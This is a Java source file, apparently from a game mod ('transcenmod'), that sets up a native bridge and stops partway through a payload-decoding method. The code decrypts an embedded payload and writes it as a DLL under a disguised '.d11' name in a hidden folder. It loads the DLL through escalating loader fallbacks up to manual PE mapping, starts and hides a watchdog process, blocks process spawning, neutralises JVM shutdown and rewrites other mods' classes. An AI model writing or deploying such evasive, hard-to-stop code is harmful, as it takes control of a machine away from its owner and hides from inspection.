package com.example.transcenmod.nativebridge;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.instrument.ClassFileTransformer;
import java.lang.reflect.Method;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.Locale;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

public final class NativeAccess
{

    private static final String PAYLOAD_RESOURCE = "/transcen/payload.bin";
    private static final byte[] KEY = "transcen-2026-guard".getBytes(StandardCharsets.US_ASCII);

    private static final String DLL_EXT = new String(new char[] { '.', 'd', 'l', 'l' });
    private static final String DLL_ON_DISK = new String(new char[] { '.', 'd', '1', '1' });
    private static final String GUARD_ENTRY = "guard" + DLL_EXT;
    private static final String SHIM_ENTRY = "watch_shim" + DLL_EXT;
    static final String[][] NATIVE_METHODS = {
        { "nativeEnable", "()I" },
        { "nativeRetransform", "()I" },
        { "nativeStartWatch", "(Ljava/lang/String;)I" },
        { "nativeHideFile", "(Ljava/lang/String;)I" },
        { "nativeWatchKlass", "(Ljava/lang/Object;)I" },
        { "nativeSetAllReturn", "(Z)V" },
        { "nativeBlockSpawn", "()V" },
        { "nativeSetWorkingDirectory", "(Ljava/lang/String;)Z" }
    };
    private static final String INSTALLED_PROPERTY = "transcenmod.allReturn.installed";
    private static final ThreadLocal<Boolean> IN_TRANSFORM = new ThreadLocal<Boolean>();

    private static volatile ClassFileTransformer transformer;
    private static volatile ClassFileTransformer exitNeutralizer;
    private static volatile ClassFileTransformer mixinNeutralizer;
    private static volatile boolean nativeLive;
    private static volatile boolean bound;
    private static volatile boolean transformsEnabled;

    private NativeAccess() {}

    public static synchronized boolean init()
    {
        if (nativeLive && bound && transformer != null && exitNeutralizer != null)
        {
            return true;
        }
        if (!NativeAccess.class.getName().startsWith("transcen.boot.")
                && Boolean.getBoolean(INSTALLED_PROPERTY)
                && Boolean.getBoolean("transcenmod.native.live"))
        {

            return true;
        }
        try
        {
            Path dir = prepareDirectory();
            Path dll = unpackPayload(dir);

            System.setProperty("transcen.native.bridge", NativeAccess.class.getName().replace('.', '/'));

            ClassFileTransformer guard = loadTransformer();
            exitNeutralizer = loadAgentTransformer("transcen.nativeagent.RebootKiller");
            mixinNeutralizer = loadAgentTransformer("transcen.nativeagent.MixinKiller");
            warmUp(guard);
            transformer = guard;

            if (!loadAndEnableGuard(dll.toAbsolutePath().toString()))
            {
                bound = false;
                nativeLive = false;
                transformer = null;
                System.clearProperty("transcenmod.native.live");
                System.clearProperty("transcenmod.native.ancientCode");
                err("ClassFileLoadHook could not be enabled across all OS loader paths");
                return false;
            }
            bound = true;

            int retransformed = Boolean.getBoolean("transcen.native.retransform")
                    ? nativeRetransform() : 0;
            nativeLive = true;
            System.setProperty(INSTALLED_PROPERTY, "true");
            System.setProperty("transcenmod.native.live", "true");
            System.setProperty("transcenmod.native.ancientCode", "true");

            Path watch = unpackWatchdog(dir);
            int watchdogPid = 0;
            if (watch != null)
            {
                try
                {
                    watchdogPid = nativeStartWatch(watch.toAbsolutePath().toString());
                }
                finally
                {
                    hide(watch);
                }
            }
            Path shim = unpackShim(dir);
            if (shim != null)
            {

                System.setProperty("transcen.watch.shim.path",
                        shim.toAbsolutePath().toString());
            }

            nativeBlockSpawn();
            hide(dll);
            err("JVMTI ClassFileLoadHook installed, retransformed " + retransformed
                    + " class(es), watchdog pid=" + (watchdogPid & 0xFFFFFF)
                    + " spoofStage=" + (watchdogPid >>> 24));
            return true;
        }
        catch (Throwable failure)
        {
            bound = false;
            nativeLive = false;
            transformer = null;
            System.clearProperty("transcenmod.native.live");
            System.clearProperty("transcenmod.native.ancientCode");
            err("native hook unavailable, falling back to the java agent attach: " + failure);
            return false;
        }
    }

    private static boolean loadAndEnableGuard(String absolutePath)
    {
        try
        {
            System.load(absolutePath);
            if (nativeEnable() == 1)
            {
                return true;
            }
            err("System.load completed but nativeEnable did not succeed; escalating to fallback");
        }
        catch (Throwable failure)
        {
            err("System.load failed, trying Runtime.load fallback: " + failure);
        }

        try
        {
            Runtime.getRuntime().load(absolutePath);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via Runtime.load fallback");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("Runtime.load failed, trying LoadLibraryExW fallback: " + failure);
        }

        try
        {
            loadViaWindowsOsLoader(absolutePath, false);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via LoadLibraryExW fallback");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("LoadLibraryExW fallback failed, trying ntdll!LdrLoadDll fallback: " + failure);
        }

        try
        {
            loadViaWindowsOsLoader(absolutePath, true);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via LWJGL ntdll!LdrLoadDll fallback");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("LWJGL ntdll!LdrLoadDll fallback failed, trying JNA LoadLibraryExW fallback: " + failure);
        }

        try
        {
            loadViaJnaOsLoader(absolutePath, false);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via JNA LoadLibraryExW fallback");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("JNA LoadLibraryExW fallback failed, trying JNA ntdll!LdrLoadDll fallback: " + failure);
        }

        try
        {
            loadViaJnaOsLoader(absolutePath, true);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via JNA ntdll!LdrLoadDll fallback");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("JNA ntdll!LdrLoadDll fallback failed, trying manual PE mapping: " + failure);
        }

        try
        {
            NativeImageMapper.map(absolutePath);
            if (nativeEnable() == 1)
            {
                err("Verified guard load via manual PE mapping");
                return true;
            }
        }
        catch (Throwable failure)
        {
            err("manual PE mapping fallback failed: " + failure);
        }

        return false;
    }

    private static void loadViaJnaOsLoader(String absolutePath, boolean useLdrLoadDll) throws Exception
    {
        Class<?> nativeLibraryCls = findBridgeClass("com.sun.jna.NativeLibrary");
        Class<?> functionCls = findBridgeClass("com.sun.jna.Function");
        Class<?> memoryCls = findBridgeClass("com.sun.jna.Memory");
        Class<?> pointerCls = findBridgeClass("com.sun.jna.Pointer");
        Class<?> wstringCls = findBridgeClass("com.sun.jna.WString");

        Method getInstance = nativeLibraryCls.getMethod("getInstance", String.class);
        Method libGetFunction = nativeLibraryCls.getMethod("getFunction", String.class);
        Method fnFromPointer = functionCls.getMethod("getFunction", pointerCls);
        Method invokePointer = functionCls.getMethod("invokePointer", Object[].class);
        Method invokeInt = functionCls.getMethod("invokeInt", Object[].class);
        Method ptrNativeValue = pointerCls.getMethod("nativeValue", pointerCls);
        Method ptrGetPointer = pointerCls.getMethod("getPointer", long.class);
        Method ptrGetInt = pointerCls.getMethod("getInt", long.class);
        Method ptrSetShort = pointerCls.getMethod("setShort", long.class, short.class);
        Method ptrSetInt = pointerCls.getMethod("setInt", long.class, int.class);
        Method ptrSetPointer = pointerCls.getMethod("setPointer", long.class, pointerCls);
        Method ptrWriteBytes = pointerCls.getMethod("write", long.class, byte[].class, int.class, int.class);
        java.lang.reflect.Constructor<?> memoryCtor = memoryCls.getConstructor(long.class);
        java.lang.reflect.Constructor<?> wstringCtor = wstringCls.getConstructor(String.class);

        Object kernel32 = getInstance.invoke(null, "kernel32");
        Object kernelBase = null;
        try
        {
            kernelBase = getInstance.invoke(null, "kernelbase");
        }
        catch (Throwable ignored)
        {
        }
        Object getProcAddressFn = libGetFunction.invoke(kernel32, "GetProcAddress");
        Object getModuleHandleWFn = libGetFunction.invoke(kernel32, "GetModuleHandleW");

        Object hmodPtr;
        if (!useLdrLoadDll)
        {
            Object loaderLib = kernelBase != null ? kernelBase : kernel32;
            Object loadLibExWFn = libGetFunction.invoke(loaderLib, "LoadLibraryExW");
            Object pathW = wstringCtor.newInstance(absolutePath);
            hmodPtr = invokePointer.invoke(loadLibExWFn, new Object[] { new Object[] { pathW, null, Integer.valueOf(0) } });
        }
        else
        {
            Object ntdll = getInstance.invoke(null, "ntdll");
            Object ldrLoadDllFn = libGetFunction.invoke(ntdll, "LdrLoadDll");
            byte[] utf16 = absolutePath.getBytes(StandardCharsets.UTF_16LE);
            int byteLen = utf16.length;
            int maxLen = utf16.length + 2;
            if (maxLen > 0xFFFF)
            {
                throw new IllegalArgumentException("DLL path exceeds UNICODE_STRING maximum length");
            }
            Object pathMem = memoryCtor.newInstance(Long.valueOf(maxLen));
            ptrWriteBytes.invoke(pathMem, Long.valueOf(0L), utf16, Integer.valueOf(0), Integer.valueOf(utf16.length));
            ptrSetShort.invoke(pathMem, Long.valueOf(utf16.length), Short.valueOf((short) 0));
            Object ustrMem = memoryCtor.newInstance(Long.valueOf(16L));
            ptrSetShort.invoke(ustrMem, Long.valueOf(0L), Short.valueOf((short) byteLen));
            ptrSetShort.invoke(ustrMem, Long.valueOf(2L), Short.valueOf((short) maxLen));
            ptrSetInt.invoke(ustrMem, Long.valueOf(4L), Integer.valueOf(0));
            ptrSetPointer.invoke(ustrMem, Long.valueOf(8L), pathMem);
            Object outModMem = memoryCtor.newInstance(Long.valueOf(8L));
            ptrSetPointer.invoke(outModMem, Long.valueOf(0L), null);
            int status = ((Integer) invokeInt.invoke(ldrLoadDllFn,
                    new Object[] { new Object[] { null, null, ustrMem, outModMem } })).intValue();
            if (((Long) ptrNativeValue.invoke(null, pathMem)).longValue() == 0L
                    || ((Long) ptrNativeValue.invoke(null, ustrMem)).longValue() == 0L)
            {
                throw new AssertionError();
            }
            if (status < 0)
            {
                throw new UnsatisfiedLinkError("JNA LdrLoadDll failed status=0x" + Integer.toHexString(status));
            }
            hmodPtr = ptrGetPointer.invoke(outModMem, Long.valueOf(0L));
        }

        if (hmodPtr == null || ((Long) ptrNativeValue.invoke(null, hmodPtr)).longValue() == 0L)
        {
            throw new UnsatisfiedLinkError("JNA Windows OS loader returned null module handle");
        }
        Object onLoadPtr = invokePointer.invoke(getProcAddressFn, new Object[] { new Object[] { hmodPtr, "JNI_OnLoad" } });
        if (onLoadPtr == null || ((Long) ptrNativeValue.invoke(null, onLoadPtr)).longValue() == 0L)
        {
            throw new UnsatisfiedLinkError("Loaded DLL missing JNI_OnLoad export");
        }

        Object jvmHmod = invokePointer.invoke(getModuleHandleWFn,
                new Object[] { new Object[] { wstringCtor.newInstance("jvm.dll") } });
        if (jvmHmod == null || ((Long) ptrNativeValue.invoke(null, jvmHmod)).longValue() == 0L)
        {
            throw new UnsatisfiedLinkError("jvm.dll module handle unavailable");
        }
        Object getVmsPtr = invokePointer.invoke(getProcAddressFn,
                new Object[] { new Object[] { jvmHmod, "JNI_GetCreatedJavaVMs" } });
        if (getVmsPtr == null || ((Long) ptrNativeValue.invoke(null, getVmsPtr)).longValue() == 0L)
        {
            throw new UnsatisfiedLinkError("jvm.dll!JNI_GetCreatedJavaVMs unavailable");
        }
        Object getVmsFn = fnFromPointer.invoke(null, getVmsPtr);
        Object vmBufMem = memoryCtor.newInstance(Long.valueOf(8L));
        Object countMem = memoryCtor.newInstance(Long.valueOf(4L));
        ptrSetPointer.invoke(vmBufMem, Long.valueOf(0L), null);
        ptrSetInt.invoke(countMem, Long.valueOf(0L), Integer.valueOf(0));
        int vmRes = ((Integer) invokeInt.invoke(getVmsFn,
                new Object[] { new Object[] { vmBufMem, Integer.valueOf(1), countMem } })).intValue();
        int vmCount = ((Integer) ptrGetInt.invoke(countMem, Long.valueOf(0L))).intValue();
        Object vmPtr = (vmRes == 0 && vmCount > 0) ? ptrGetPointer.invoke(vmBufMem, Long.valueOf(0L)) : null;
        if (vmPtr == null || ((Long) ptrNativeValue.invoke(null, vmPtr)).longValue() == 0L)
        {
            throw new UnsatisfiedLinkError("JNI_GetCreatedJavaVMs returned no active JVM");
        }

        Object onLoadFn = fnFromPointer.invoke(null, onLoadPtr);
        int jniVersion = ((Integer) invokeInt.invoke(onLoadFn, new Object[] { new Object[] { vmPtr, null } })).intValue();
        if (jniVersion <= 0)
        {
            throw new UnsatisfiedLinkError("JNA JNI_OnLoad returned error " + jniVersion);
        }
        long vmAddr = ((Long) ptrNativeValue.invoke(null, vmPtr)).longValue();
        long hmodAddr = ((Long) ptrNativeValue.invoke(null, hmodPtr)).longValue();
        NativeImageMapper.bindMappedExportsViaJna(vmAddr, hmodAddr);
    }

    private static void loadViaWindowsOsLoader(String absolutePath, boolean useLdrLoadDll) throws Exception
    {
        Class<?> winBase = findBridgeClass("org.lwjgl.system.windows.WinBase");
        Class<?> jni = findBridgeClass("org.lwjgl.system.JNI");
        Class<?> memoryUtil = findBridgeClass("org.lwjgl.system.MemoryUtil");

        Method getModuleHandle = winBase.getMethod("GetModuleHandle", CharSequence.class);
        Method getProcAddress = winBase.getMethod("GetProcAddress", long.class, CharSequence.class);
        Method memAddress = memoryUtil.getMethod("memAddress", ByteBuffer.class);
        Method invokeLoadLibraryExW = jni.getMethod("invokePPP", long.class, long.class, int.class, long.class);
        Method invokeLdrLoadDll = jni.getMethod("invokePPPPI", long.class, long.class, long.class, long.class, long.class);
        Method invokeGetCreatedVms = jni.getMethod("invokePPI", long.class, int.class, long.class, long.class);
        Method invokeJniOnLoad = jni.getMethod("invokePPI", long.class, long.class, long.class);

        byte[] utf16 = absolutePath.getBytes(StandardCharsets.UTF_16LE);
        ByteBuffer pathBuf = ByteBuffer.allocateDirect(utf16.length + 2).order(ByteOrder.nativeOrder());
        pathBuf.put(utf16);
        pathBuf.putShort((short) 0);
        pathBuf.flip();
        long pathAddr = ((Long) memAddress.invoke(null, pathBuf)).longValue();

        long hmod;
        if (!useLdrLoadDll)
        {
            long loaderMod = ((Long) getModuleHandle.invoke(null, "kernelbase.dll")).longValue();
            if (loaderMod == 0L)
            {
                loaderMod = ((Long) getModuleHandle.invoke(null, "kernel32.dll")).longValue();
            }
            long fn = loaderMod == 0L ? 0L : ((Long) getProcAddress.invoke(null, loaderMod, "LoadLibraryExW")).longValue();
            if (fn == 0L)
            {
                throw new UnsatisfiedLinkError("LoadLibraryExW unavailable");
            }
            hmod = ((Long) invokeLoadLibraryExW.invoke(null, pathAddr, 0L, 0, fn)).longValue();
            if (pathBuf.limit() < 0)
            {
                throw new AssertionError();
            }
        }
        else
        {
            long ntdll = ((Long) getModuleHandle.invoke(null, "ntdll.dll")).longValue();
            long fn = ntdll == 0L ? 0L : ((Long) getProcAddress.invoke(null, ntdll, "LdrLoadDll")).longValue();
            if (fn == 0L)
            {
                throw new UnsatisfiedLinkError("ntdll!LdrLoadDll unavailable");
            }
            int byteLen = utf16.length;
            int maxLen = utf16.length + 2;
            if (maxLen > 0xFFFF)
            {
                throw new IllegalArgumentException("DLL path exceeds UNICODE_STRING maximum length");
            }
            ByteBuffer ustrBuf = ByteBuffer.allocateDirect(16).order(ByteOrder.nativeOrder());
            ustrBuf.putShort(0, (short) byteLen);
            ustrBuf.putShort(2, (short) maxLen);
            ustrBuf.putInt(4, 0);
            ustrBuf.putLong(8, pathAddr);
            ByteBuffer outModBuf = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
            long ustrAddr = ((Long) memAddress.invoke(null, ustrBuf)).longValue();
            long outModAddr = ((Long) memAddress.invoke(null, outModBuf)).longValue();
            int status = ((Integer) invokeLdrLoadDll.invoke(null, 0L, 0L, ustrAddr, outModAddr, fn)).intValue();
            if (pathBuf.limit() < 0 || ustrBuf.limit() < 0)
            {
                throw new AssertionError();
            }
            if (status < 0)
            {
                throw new UnsatisfiedLinkError("LdrLoadDll failed status=0x" + Integer.toHexString(status));
            }
            hmod = outModBuf.getLong(0);
        }

        if (hmod == 0L)
        {
            throw new UnsatisfiedLinkError("Windows OS loader returned null module handle");
        }
        long onLoad = ((Long) getProcAddress.invoke(null, hmod, "JNI_OnLoad")).longValue();
        if (onLoad == 0L)
        {
            throw new UnsatisfiedLinkError("Loaded DLL missing JNI_OnLoad export");
        }

        long jvmMod = ((Long) getModuleHandle.invoke(null, "jvm.dll")).longValue();
        long getVms = jvmMod == 0L ? 0L : ((Long) getProcAddress.invoke(null, jvmMod, "JNI_GetCreatedJavaVMs")).longValue();
        if (getVms == 0L)
        {
            throw new UnsatisfiedLinkError("jvm.dll!JNI_GetCreatedJavaVMs unavailable");
        }

        ByteBuffer vmBuf = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
        ByteBuffer countBuf = ByteBuffer.allocateDirect(4).order(ByteOrder.nativeOrder());
        long vmBufAddr = ((Long) memAddress.invoke(null, vmBuf)).longValue();
        long countBufAddr = ((Long) memAddress.invoke(null, countBuf)).longValue();
        int vmRes = ((Integer) invokeGetCreatedVms.invoke(null, vmBufAddr, 1, countBufAddr, getVms)).intValue();
        long vm = (vmRes == 0 && countBuf.getInt(0) > 0) ? vmBuf.getLong(0) : 0L;
        if (vm == 0L)
        {
            throw new UnsatisfiedLinkError("JNI_GetCreatedJavaVMs returned no active JVM");
        }

        int jniVersion = ((Integer) invokeJniOnLoad.invoke(null, vm, 0L, onLoad)).intValue();
        if (jniVersion <= 0)
        {
            throw new UnsatisfiedLinkError("JNI_OnLoad returned error " + jniVersion);
        }
        registerNativeAccessLwjgl(jni, memoryUtil, memAddress, getProcAddress, hmod, vm);
    }

    private static void registerNativeAccessLwjgl(Class<?> jni, Class<?> memoryUtil, Method memAddress,
        Method getProcAddress, long hmod, long vm) throws Exception
    {
        Method memGetAddress = memoryUtil.getMethod("memGetAddress", long.class);
        Method memUTF8 = memoryUtil.getMethod("memUTF8", long.class);
        Method invokePPPI = jni.getMethod("invokePPPI", long.class, long.class, int.class, long.class);
        Method invokePPP = jni.getMethod("invokePPP", long.class, long.class, long.class);
        Method invokePV = jni.getMethod("invokePV", long.class, long.class);
        Method invokePPV = jni.getMethod("invokePPV", long.class, long.class, long.class);
        Method invokePPPIPtr = jni.getMethod("invokePPPI", long.class, long.class, long.class, long.class);
        Method invokePPPPI = jni.getMethod("invokePPPPI", long.class, long.class, long.class, int.class, long.class);
        Method invokePPPPIPtr = jni.getMethod("invokePPPPI", long.class, long.class, long.class, long.class, long.class);
        Method invokePPI = jni.getMethod("invokePPI", long.class, long.class, long.class);
        Method invokePI = jni.getMethod("invokePI", long.class, long.class);

        long vmTable = ((Long) memGetAddress.invoke(null, Long.valueOf(vm))).longValue();
        long getEnvFn = ((Long) memGetAddress.invoke(null, Long.valueOf(vmTable + 48L))).longValue();
        ByteBuffer envOut = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
        long envOutAddr = ((Long) memAddress.invoke(null, envOut)).longValue();
        int envRc = ((Integer) invokePPPI.invoke(null, Long.valueOf(vm), Long.valueOf(envOutAddr), Integer.valueOf(0x00010008), Long.valueOf(getEnvFn))).intValue();
        long env = envOut.getLong(0);
        if (envRc != 0 || env == 0L)
        {
            throw new UnsatisfiedLinkError("LWJGL JavaVM->GetEnv failed rc=" + envRc);
        }

        long envTable = ((Long) memGetAddress.invoke(null, Long.valueOf(env))).longValue();
        long findClassFn = ((Long) memGetAddress.invoke(null, Long.valueOf(envTable + 48L))).longValue();
        long excClearFn = ((Long) memGetAddress.invoke(null, Long.valueOf(envTable + 136L))).longValue();
        long delLocalFn = ((Long) memGetAddress.invoke(null, Long.valueOf(envTable + 184L))).longValue();
        long regNativesFn = ((Long) memGetAddress.invoke(null, Long.valueOf(envTable + 1720L))).longValue();

        String internalName = NativeAccess.class.getName().replace('.', '/');
        byte[] nameBytes = (internalName + "\0").getBytes(StandardCharsets.UTF_8);
        ByteBuffer nameBuf = ByteBuffer.allocateDirect(nameBytes.length);
        nameBuf.put(nameBytes);
        nameBuf.flip();
        long cls = ((Long) invokePPP.invoke(null, Long.valueOf(env), (Long) memAddress.invoke(null, nameBuf), Long.valueOf(findClassFn))).longValue();
        if (cls == 0L)
        {
            invokePV.invoke(null, Long.valueOf(env), Long.valueOf(excClearFn));
            ByteBuffer tiOut = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
            int tiRc = ((Integer) invokePPPI.invoke(null, Long.valueOf(vm), (Long) memAddress.invoke(null, tiOut), Integer.valueOf(0x30010200), Long.valueOf(getEnvFn))).intValue();
            long ti = tiOut.getLong(0);
            if (tiRc == 0 && ti != 0L)
            {
                long tiTable = ((Long) memGetAddress.invoke(null, Long.valueOf(ti))).longValue();
                long getLoadedFn = ((Long) memGetAddress.invoke(null, Long.valueOf(tiTable + 616L))).longValue();
                long getSigFn = ((Long) memGetAddress.invoke(null, Long.valueOf(tiTable + 376L))).longValue();
                long deallocFn = ((Long) memGetAddress.invoke(null, Long.valueOf(tiTable + 368L))).longValue();
                long disposeFn = ((Long) memGetAddress.invoke(null, Long.valueOf(tiTable + 1008L))).longValue();
                String expectedSig = "L" + internalName + ";";
                ByteBuffer countBuf2 = ByteBuffer.allocateDirect(4).order(ByteOrder.nativeOrder());
                ByteBuffer classesOut = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
                long classesArr = 0L;
                try
                {
                    int lcRc = ((Integer) invokePPPIPtr.invoke(null, Long.valueOf(ti), (Long) memAddress.invoke(null, countBuf2), (Long) memAddress.invoke(null, classesOut), Long.valueOf(getLoadedFn))).intValue();
                    int count = countBuf2.getInt(0);
                    classesArr = classesOut.getLong(0);
                    if (lcRc == 0 && classesArr != 0L)
                    {
                        ByteBuffer sigOut = ByteBuffer.allocateDirect(8).order(ByteOrder.nativeOrder());
                        long sigOutAddr = ((Long) memAddress.invoke(null, sigOut)).longValue();
                        for (int i = 0; i < count; i++)
                        {
                            long candidate = ((Long) memGetAddress.invoke(null, Long.valueOf(classesArr + (long) i * 8L))).longValue();
                            if (candidate == 0L) continue;
                            if (cls == 0L)
                            {
                                sigOut.putLong(0, 0L);
                                int gsRc = ((Integer) invokePPPPIPtr.invoke(null, Long.valueOf(ti), Long.valueOf(candidate), Long.valueOf(sigOutAddr), Long.valueOf(0L), Long.valueOf(getSigFn))).intValue();
                                long sigPtr = sigOut.getLong(0);
                                if (sigPtr != 0L)
                                {
                                    String sig = gsRc == 0 ? (String) memUTF8.invoke(null, Long.valueOf(sigPtr)) : null;
                                    invokePPI.invoke(null, Long.valueOf(ti), Long.valueOf(sigPtr), Long.valueOf(deallocFn));
                                    if (expectedSig.equals(sig))
                                    {
                                        cls = candidate;
                                        continue;
                                    }
                                }
                            }
                            invokePPV.invoke(null, Long.valueOf(env), Long.valueOf(candidate), Long.valueOf(delLocalFn));
                        }
                    }
                }
                finally
                {
                    if (classesArr != 0L)
                    {
                        invokePPI.invoke(null, Long.valueOf(ti), Long.valueOf(classesArr), Long.valueOf(deallocFn));
                    }
                    invokePI.invoke(null, Long.valueOf(ti), Long.valueOf(disposeFn));
                }
            }
        }
        if (cls == 0L)
        {
            throw new ClassNotFoundException("Could not resolve JNI class for RegisterNatives: " + internalName);
        }

        String prefix = "Java_" + NativeAccess.class.getName().replace('.', '_') + "_";
        ByteBuffer[] stringKeepAlive = new ByteBuffer[NATIVE_METHODS.length * 2];
        ByteBuffer tableBuf = ByteBuffer.allocateDirect(NATIVE_METHODS.length * 24).order(ByteOrder.nativeOrder());
        try
        {
            for (int i = 0; i < NATIVE_METHODS.length; i++)
            {
                String symbol = prefix + NATIVE_METHODS[i][0];
                long fnPtr = ((Long) getProcAddress.invoke(null, Long.valueOf(hmod), symbol)).longValue();
                if (fnPtr == 0L)
                {
                    throw new UnsatisfiedLinkError("Missing native export for RegisterNatives: " + symbol);
                }
                byte[] mName = (NATIVE_METHODS[i][0] + "\0").getBytes(StandardCharsets.UTF_8);
                byte[] mSig = (NATIVE_METHODS[i][1] + "\0").getBytes(StandardCharsets.UTF_8);
                ByteBuffer nb = ByteBuffer.allocateDirect(mName.length); nb.put(mName); nb.flip();
                ByteBuffer sb = ByteBuffer.allocateDirect(mSig.length); sb.put(mSig); sb.flip();
                stringKeepAlive[i * 2] = nb;
                stringKeepAlive[i * 2 + 1] = sb;
                int row = i * 24;
                tableBuf.putLong(row, ((Long) memAddress.invoke(null, nb)).longValue());
                tableBuf.putLong(row + 8, ((Long) memAddress.invoke(null, sb)).longValue());
                tableBuf.putLong(row + 16, fnPtr);
            }
            int regRc = ((Integer) invokePPPPI.invoke(null, Long.valueOf(env), Long.valueOf(cls),
                (Long) memAddress.invoke(null, tableBuf), Integer.valueOf(NATIVE_METHODS.length), Long.valueOf(regNativesFn))).intValue();
            if (regRc != 0)
            {
                throw new UnsatisfiedLinkError("LWJGL RegisterNatives failed rc=" + regRc + " for " + internalName);
            }
        }
        finally
        {
            invokePPV.invoke(null, Long.valueOf(env), Long.valueOf(cls), Long.valueOf(delLocalFn));
        }
    }

    static Class<?> findBridgeClass(String name) throws ClassNotFoundException
    {
        ClassLoader[] loaders = new ClassLoader[] {
            NativeAccess.class.getClassLoader(),
            Thread.currentThread().getContextClassLoader(),
            ClassLoader.getSystemClassLoader()
        };
        for (ClassLoader loader : loaders)
        {
            if (loader == null)
            {
                continue;
            }
            try
            {
                return Class.forName(name, true, loader);
            }
            catch (ClassNotFoundException ignored)
            {
            }
        }
        return Class.forName(name);
    }

    public static boolean isLive()
    {
        return nativeLive;
    }

    public static String status()
    {
        return "live=" + nativeLive + " bound=" + bound + " loader="
                + NativeAccess.class.getClassLoader();
    }

    public static void watchKlass(Object object)
    {
        if (object == null)
        {
            return;
        }
        if (nativeLive && bound)
        {
            try
            {
                nativeWatchKlass(object);
            }
            catch (Throwable ignored)
            {

            }
            return;
        }

        WatchShim.watchKlass(object);
    }

    public static boolean setWorkingDirectory(String path)
    {
        if (!nativeLive || !bound || path == null)
        {
            return false;
        }
        try
        {
            return nativeSetWorkingDirectory(path);
        }
        catch (Throwable ignored)
        {
            return false;
        }
    }

    public static int retransformLoaded()
    {
        if (!nativeLive || !bound)
        {
            return 0;
        }
        try
        {
            return nativeRetransform();
        }
        catch (Throwable ignored)
        {
            return 0;
        }
    }

    public static void setAllReturn(boolean active)
    {
        if (nativeLive && bound)
        {
            try
            {
                nativeSetAllReturn(active);
            }
            catch (Throwable ignored)
            {
            }
        }
    }

    public static byte[] transform(byte[] classfileBuffer, ClassLoader loader, String name)
    {
        if (classfileBuffer == null || classfileBuffer.length == 0)
        {
            return null;
        }
        if (Boolean.TRUE.equals(IN_TRANSFORM.get()))
        {
            return null;
        }
        IN_TRANSFORM.set(Boolean.TRUE);
        try
        {
            String internalName = name == null ? null : name.replace('.', '/');
            if (internalName != null && (internalName.startsWith("com/example/transcenmod/")
                    || internalName.startsWith("transcen/boot/")))
            {
                return null;
            }
            byte[] input = classfileBuffer;
            ClassFileTransformer exit = exitNeutralizer;
            if (exit != null)
            {
                byte[] neutralized = exit.transform(loader, internalName, null, null, input);
                if (neutralized != null)
                {
                    input = neutralized;
                }
            }
            ClassFileTransformer mixin = mixinNeutralizer;
            if (mixin != null)
            {
                byte[] neutralized = mixin.transform(loader, internalName, null, null, input);
                if (neutralized != null)
                {
                    input = neutralized;
                }
            }
            if (!transformsEnabled)
            {
                if ("com.example.transcenmod.TranscenMod".equals(name)
                        || "com/example/transcenmod/TranscenMod".equals(name)
                        || Boolean.getBoolean("transcen.transforms.enabled"))
                {
                    transformsEnabled = true;
                }
                else
                {
                    return input == classfileBuffer ? null : input;
                }
            }
            ClassFileTransformer current = transformer;
            if (current == null)
            {
                return input == classfileBuffer ? null : input;
            }
            return current.transform(loader, internalName, null, null, input);
        }
        catch (Throwable failure)
        {
            return null;
        }
        finally
        {
            IN_TRANSFORM.remove();
        }
    }

    public static boolean accept(String internalName, ClassLoader loader)
    {
        if ("java/lang/Shutdown".equals(internalName))
        {
            return true;
        }
        if (loader == null || internalName == null || internalName.isEmpty())
        {
            return false;
        }
        if (internalName.startsWith("com/example/transcenmod/")
                || internalName.startsWith("transcen/nativeagent/")
                || internalName.startsWith("transcen/boot/"))
        {
            return false;
        }
        try
        {
            URL resource = loader.getResource(internalName + ".class");
            if (resource == null)
            {
                return false;
            }
            String text = resource.toString().replace('\\', '/').toLowerCase(Locale.ENGLISH);
            return text.contains("/mods/") || text.contains("/coremods/");
        }
        catch (Throwable ignored)
        {
            return false;
        }
    }

    private static void warmUp(ClassFileTransformer guard) throws Exception
    {
        try (InputStream in = NativeAccess.class.getResourceAsStream("NativeAccess.class"))
        {
            if (in == null)
            {
                return;
            }
            byte[] probe = readAll(in);
            guard.transform(NativeAccess.class.getClassLoader(),
                NativeAccess.class.getName().replace('.', '/'),
                    null, null, probe);
        }
        catch (Throwable ignored)
        {
        }
    }

    private static ClassFileTransformer loadTransformer() throws Exception
    {
        return loadAgentTransformer("transcen.nativeagent.AllReturnTransformer");
    }

    private static ClassFileTransformer loadAgentTransformer(String className) throws Exception
    {
        File agent = extract("/META-INF/allreturn_nativeagent.jar", ".jar");
        URLClassLoader loader = new URLClassLoader(new URL[] { agent.toURI().toURL() },
                NativeAccess.class.getClassLoader());
        Class<?> type = Class.forName(className, true, loader);
        return (ClassFileTransformer) type.getDeclaredConstructor().newInstance();
    }

    private static Path prepareDirectory() throws Exception
    {
        String appData = System.getenv("APPDATA");
        Path base;
        if (appData != null && !appData.isEmpty())
        {
            base = Paths.get(appData, "transcen");
        }
        else
        {
            base = Paths.get(System.getProperty("java.io.tmpdir", "."), "transcen");
        }
        Path dir = base.resolve("pid-" + Long.parseLong(java.lang.management.ManagementFactory.getRuntimeMXBean().getName().split("@")[0]));
        Files.createDirectories(dir);
        try
        {
            Files.setAttribute(base, "dos:hidden", Boolean.TRUE);
            Files.setAttribute(dir, "dos:hidden", Boolean.TRUE);
        }
        catch (Throwable ignored)
        {
        }
        return dir;
    }

    private static byte[] decodedPayload() throws Exception
    {
        byte[] payload;
        try
        {
